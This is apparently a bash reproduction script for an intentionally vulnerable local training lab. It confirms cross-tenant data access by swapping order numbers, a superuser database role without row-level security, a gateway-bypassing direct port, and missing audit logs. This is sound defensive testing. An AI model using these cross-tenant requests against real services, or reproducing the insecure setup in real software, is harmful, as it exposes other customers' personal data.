#!/usr/bin/env bash
# main（脆弱な構成）で、4つの層の不備がすべて再現できることを1件ずつ確かめる。
# 期待どおりでない応答が1件でもあれば終了コード 1 で止まる（再現できなかった＝修正済みの可能性）。
set -euo pipefail
# 想定外のコマンド失敗（修正済みの構成で curl が HTTP エラーを受けた場合など）も、元の終了コードではなく 1 にそろえる
trap 'echo "FAIL: not reproduced (command failed at line ${LINENO}: ${BASH_COMMAND})" >&2; exit 1' ERR

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-18760}"
DIRECT_PORT="${LAB_DIRECT_PORT:-18761}"
BASE_URL="http://127.0.0.1:${PORT}"
SERVICE_ID="jusnity-label-order-lab"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
# サービスの識別子だけを確かめる（variant は見ない）。修正済みの構成に当てたとき、/ready ではなく不備の再現そのもの（層1の最初のリクエスト）の所で落ちるようにするため
ready_ok=0
for _ in $(seq 1 30); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")==sys.argv[1] else 1)' "$SERVICE_ID" 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: ${SERVICE_ID} did not become ready on ${BASE_URL} (another service on this port, or the stack is not up)" >&2
  exit 1
fi

pre_logs="$(docker compose exec -T db psql -U postgres -d lab_portal -t -A -c "SELECT count(*) FROM access_audit_logs;")"
if ! [[ "$pre_logs" =~ ^[0-9]+$ ]]; then
  echo "ERROR: could not read access_audit_logs (got '${pre_logs}')" >&2
  exit 1
fi

echo "=== [1] Layer 1: another tenant reads / downloads / searches sender info by order number ==="
# 正の対照：自社の注文一覧（q なし）は自社分だけ
curl -fsS -m 5 -H "Authorization: Bearer tok_lab_bravo_ship" "${BASE_URL}/api/orders" > "$TMP_DIR/own_list.json"
# 他社（tenant 1）の注文番号へ差し替え
curl -fsS -m 5 -H "Authorization: Bearer tok_lab_bravo_ship" "${BASE_URL}/api/orders/LO-100101" > "$TMP_DIR/cross_view.json"
curl -fsS -m 5 -H "Authorization: Bearer tok_lab_bravo_ship" "${BASE_URL}/api/orders/LO-100101/sender.csv" > "$TMP_DIR/cross_export.csv"
# 検索の分岐で絞り込みが抜けている
curl -fsS -m 5 -G -H "Authorization: Bearer tok_lab_bravo_ship" --data-urlencode "q=架空教材商事" "${BASE_URL}/api/orders" > "$TMP_DIR/cross_search.json"
# 未ログインは 401（認証はある。足りないのは認可）
unauth_code="$(curl -s -o /dev/null -w '%{http_code}' -m 5 "${BASE_URL}/api/orders/LO-100101")"

python3 - "$TMP_DIR/own_list.json" "$TMP_DIR/cross_view.json" "$TMP_DIR/cross_export.csv" "$TMP_DIR/cross_search.json" "$unauth_code" <<'PY'
import csv, json, pathlib, sys

own = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
view = json.loads(pathlib.Path(sys.argv[2]).read_text(encoding="utf-8"))
rows = list(csv.DictReader(pathlib.Path(sys.argv[3]).read_text(encoding="utf-8").splitlines()))
search = json.loads(pathlib.Path(sys.argv[4]).read_text(encoding="utf-8"))
unauth = sys.argv[5]

if [x.get("order_no") for x in own.get("items", [])] != ["LO-100201"]:
    sys.exit(f"FAIL: positive control (own list without q) expected ['LO-100201'], got {own}")
if view.get("tenant_id") != 1 or view.get("sender_phone") != "090-0000-0011" or view.get("sender_email") != "taro.yamada@example.invalid":
    sys.exit(f"FAIL: expected tenant 2 to read LO-100101 sender info on vulnerable main, got {view}")
if len(rows) != 1 or rows[0].get("sender_contact") != "山田 太郎" or rows[0].get("sender_address") != "東京都サンプル区架空町1-2-3":
    sys.exit(f"FAIL: expected tenant 2 to download LO-100101 sender CSV on vulnerable main, got {rows}")
codes = sorted(x.get("order_no") for x in search.get("items", []))
if codes != ["LO-100101", "LO-100102"]:
    sys.exit(f"FAIL: expected search by tenant 2 to return tenant 1 orders, got {codes}")
if unauth != "401":
    sys.exit(f"FAIL: expected unauthenticated request to be 401 on main, got {unauth}")

print("REPRODUCED Layer 1: tenant 2 read LO-100101 (phone/email), downloaded its sender CSV, and searched out tenant 1 orders "
      f"{codes}; own list without q stayed scoped (authentication exists, authorization is missing).")
PY

echo "=== [2] Layer 2: DB role is superuser and no tenant isolation exists in the database ==="
docker compose exec -T api python3 - <<'PY'
import os, sys, psycopg

with psycopg.connect(os.environ["DATABASE_URL"]) as conn:
    is_super, bypass = conn.execute(
        "SELECT rolsuper, rolbypassrls FROM pg_roles WHERE rolname = current_user"
    ).fetchone()
    visible = conn.execute("SELECT count(*) FROM label_orders").fetchone()[0]
    rls = conn.execute("SELECT relrowsecurity FROM pg_class WHERE relname = 'label_orders'").fetchone()[0]
    deleted = conn.execute("DELETE FROM label_orders WHERE order_no = 'LO-100101'").rowcount
    conn.rollback()

if is_super is not True:
    sys.exit(f"FAIL: expected lab_app to be SUPERUSER on vulnerable main, got {is_super}")
if visible != 4:
    sys.exit(f"FAIL: expected app role without tenant context to see all 4 orders, got {visible}")
if rls is not False:
    sys.exit(f"FAIL: expected no row level security on label_orders in main, got {rls}")
if deleted != 1:
    sys.exit(f"FAIL: expected app role to be able to delete another tenant's order (rolled back), got rowcount={deleted}")
print(f"REPRODUCED Layer 2: app role is SUPERUSER (RLS and grants do not apply), sees all {visible} orders with no tenant context, "
      "RLS is off, and could delete another tenant's order (rolled back).")
PY

echo "=== [3] Layer 3: direct backend port bypasses the gateway, app network has no isolation ==="
direct_resp="$(curl -fsS -m 3 "http://127.0.0.1:${DIRECT_PORT}/ready" || true)"
if ! printf '%s' "$direct_resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")==sys.argv[1] else 1)' "$SERVICE_ID" 2>/dev/null; then
  echo "FAIL: expected direct backend port ${DIRECT_PORT} to serve ${SERVICE_ID}" >&2
  exit 1
fi
api_cid="$(docker compose ps -q api)"
if [[ -z "$api_cid" ]]; then
  echo "FAIL: api container not found" >&2
  exit 1
fi
internal_flags="$(docker inspect -f '{{range $k, $v := .NetworkSettings.Networks}}{{$k}} {{end}}' "$api_cid" | xargs -n1 docker network inspect -f '{{.Internal}}' | sort -u | tr '\n' ' ')"
if [[ "$internal_flags" != "false " ]]; then
  echo "FAIL: expected api to be attached only to non-internal networks on main, got '${internal_flags}'" >&2
  exit 1
fi
echo "REPRODUCED Layer 3: direct port ${DIRECT_PORT} serves the API without the gateway, and api networks are not internal."

echo "=== [4] Layer 4: none of the above accesses (including the download) left an access record ==="
post_logs="$(docker compose exec -T db psql -U postgres -d lab_portal -t -A -c "SELECT count(*) FROM access_audit_logs;")"
if [[ "${post_logs}" != "${pre_logs}" ]]; then
  echo "FAIL: expected 0 new audit rows on vulnerable main (pre=${pre_logs}, post=${post_logs})" >&2
  exit 1
fi
echo "REPRODUCED Layer 4: new rows in access_audit_logs = 0 (who viewed or downloaded which order cannot be traced)."
echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
